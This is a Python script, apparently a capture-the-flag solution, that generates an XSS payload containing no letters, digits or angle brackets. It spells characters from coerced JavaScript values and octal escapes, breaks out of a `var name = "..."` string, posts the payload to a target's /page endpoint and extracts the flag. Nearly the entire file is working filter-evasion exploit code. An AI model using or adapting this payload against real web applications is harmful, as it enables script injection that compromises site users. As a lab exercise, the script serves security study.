# Breaks out of `var name = "..."` with a payload free of letters, digits and <>:
# letters come from coerced strings (false, true, undefined, [object Object]),
# digits from boolean sums; the body passed to Function writes XSS as octal escapes.
import sys, re, urllib.request, urllib.parse
base = sys.argv[1].rstrip('/')

def num(n):
    return '+[]' if n == 0 else '+(' + '+'.join(['!![]'] * n) + ')'

def idx(n):
    return '[' + num(n) + ']'

src = {
    'false': '(![]+[])', 'true': '(!![]+[])', 'undefined': '([][[]]+[])',
    '[object Object]': '([]+{})',
}
def letter(c):
    for word, expr in src.items():
        if c in word:
            return expr + idx(word.index(c))
    raise ValueError(c)

def s(text):
    return '+'.join(letter(c) for c in text)

def digit(d):
    return '(' + num(d) + '+[])'

def octal(ch):
    return '"\\\\"+' + '+'.join(digit(int(d)) for d in '%03o' % ord(ch))

filt = '[][' + s('filter') + ']'
ctor = s('constructor')
body = s('alert') + '+"(\\""+' + '+'.join(octal(c) for c in 'XSS') + '+"\\")"'
payload = '";' + filt + '[' + ctor + '](' + body + ')();//'
assert not re.search(r'[A-Za-z0-9<>]', payload), payload

req = urllib.request.Request(base + '/page', data=urllib.parse.urlencode({'name': payload}).encode(), method='POST')
html = urllib.request.urlopen(req, timeout=60).read().decode('utf-8', 'replace')
m = re.search(r'FLAG\{[0-9a-f]{64}\}', html)
if not m:
    print('no flag', re.findall(r'solution-text">.*?</div>', html, re.S)[-2:])
    sys.exit(1)
print(m.group(0))
